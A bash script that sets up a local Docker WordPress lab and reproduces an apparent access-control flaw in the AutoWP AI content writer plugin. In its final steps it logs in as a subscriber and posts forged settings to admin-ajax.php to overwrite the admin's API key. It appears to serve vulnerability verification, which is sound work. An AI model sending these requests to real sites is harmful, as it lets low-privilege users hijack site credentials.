#!/usr/bin/env bash
set -euo pipefail

LAB="/tmp/wp-lab"
SLUG="autowp-ai-content-writer-rewriter"
SITE="http://127.0.0.1:7000"

mkdir -p "$LAB"
cd "$LAB"

echo "==> 1. Writing docker-compose.yml"
cat > docker-compose.yml <<'EOF'
services:
  db:
    image: mysql:8.0
    environment:
      MYSQL_ROOT_PASSWORD: root
      MYSQL_DATABASE: wordpress
      MYSQL_USER: wp
      MYSQL_PASSWORD: wp
    volumes:
      - db:/var/lib/mysql

  wordpress:
    image: wordpress:6.1-php7.4-apache
    depends_on:
      - db
    ports:
      - "127.0.0.1:7000:80"
    environment:
      WORDPRESS_DB_HOST: db
      WORDPRESS_DB_USER: wp
      WORDPRESS_DB_PASSWORD: wp
      WORDPRESS_DB_NAME: wordpress
      WORDPRESS_DEBUG: "1"
      WORDPRESS_CONFIG_EXTRA: |
        define( 'WP_DEBUG_LOG', true );
        define( 'WP_DEBUG_DISPLAY', false );
    volumes:
      - ./plugins/autowp-ai-content-writer-rewriter:/var/www/html/wp-content/plugins/autowp-ai-content-writer-rewriter

volumes:
  db:
EOF

echo "==> 2. Setting up plugin folder"
rm -rf plugins
mkdir -p plugins
cd plugins
wget -q "https://downloads.wordpress.org/plugin/${SLUG}.zip"
unzip -q "${SLUG}.zip"
rm "${SLUG}.zip"
cd "$LAB"
test -f "plugins/${SLUG}/autowp.php" || { echo "plugin missing"; exit 1; }

echo "==> 3. Starting stack from clean state"
docker compose down -v
docker compose up -d

echo "==> 4. Waiting for database"
for i in $(seq 1 60); do
  if docker compose exec -T db mysqladmin ping -h localhost -uwp -pwp --silent >/dev/null 2>&1; then
    break
  fi
  sleep 2
  if [ "$i" -eq 60 ]; then echo "database never came up"; exit 1; fi
done
sleep 5

echo "==> 5. Installing WP-CLI in the container"
docker compose exec -T wordpress bash -c 'curl -sO https://raw.githubusercontent.com/wp-cli/builds/gh-pages/phar/wp-cli.phar && mv wp-cli.phar /usr/local/bin/wp && chmod +x /usr/local/bin/wp'

echo "==> 6. Installing WordPress"
for i in 1 2 3 4 5; do
  if docker compose exec -T wordpress wp core install --url="$SITE" --title=Lab \
      --admin_user=admin --admin_password='AdminPass!2026' --admin_email=admin@lab.test \
      --skip-email --path=/var/www/html --allow-root; then
    break
  fi
  sleep 5
  if [ "$i" -eq 5 ]; then echo "core install failed"; exit 1; fi
done

echo "==> 7. Creating subscriber"
docker compose exec -T wordpress wp user create subscriber1 sub@lab.test \
  --role=subscriber --user_pass='SubPass!2026' --path=/var/www/html --allow-root

echo "==> 8. Activating plugin and seeding settings"
docker compose exec -T wordpress wp plugin activate "$SLUG" --path=/var/www/html --allow-root
docker compose exec -T wordpress wp option update autowp_settings \
  'a:2:{s:9:"api_email";s:14:"admin@lab.test";s:7:"api_key";s:13:"ADMIN-KEY-123";}' \
  --path=/var/www/html --allow-root
echo "seeded: $(docker compose exec -T wordpress wp option get autowp_settings --path=/var/www/html --allow-root)"

echo "==> 9. Anonymous control (expect 0 and no change)"
echo "response: $(curl -s -d 'action=save_autowp_settings&settings[api_email]=anon@evil.test&settings[api_key]=ANON-KEY' "$SITE/wp-admin/admin-ajax.php")"
echo "after: $(docker compose exec -T wordpress wp option get autowp_settings --path=/var/www/html --allow-root)"

echo "==> 10. Logging in as subscriber1"
rm -f jar.txt
curl -s -c jar.txt -b jar.txt "$SITE/wp-login.php" -o /dev/null
curl -s -c jar.txt -b jar.txt -o /dev/null \
  -d 'log=subscriber1&pwd=SubPass!2026&wp-submit=Log+In&redirect_to=/wp-admin/&testcookie=1' \
  "$SITE/wp-login.php"
grep -q wordpress_logged_in jar.txt || { echo "login failed"; exit 1; }

echo "==> 11. Subscriber overwrite"
curl -s -b jar.txt \
  -d 'action=save_autowp_settings&settings[api_email]=pwned@evil.test&settings[api_key]=PWNED-KEY-999' \
  "$SITE/wp-admin/admin-ajax.php" >/dev/null

RESULT=$(docker compose exec -T wordpress wp option get autowp_settings --path=/var/www/html --allow-root)
echo "after: $RESULT"
if echo "$RESULT" | grep -q 'PWNED-KEY-999'; then
  echo "RESULT: subscriber overwrote the admin API key"
else
  echo "RESULT: overwrite did not happen"
  exit 1
fi
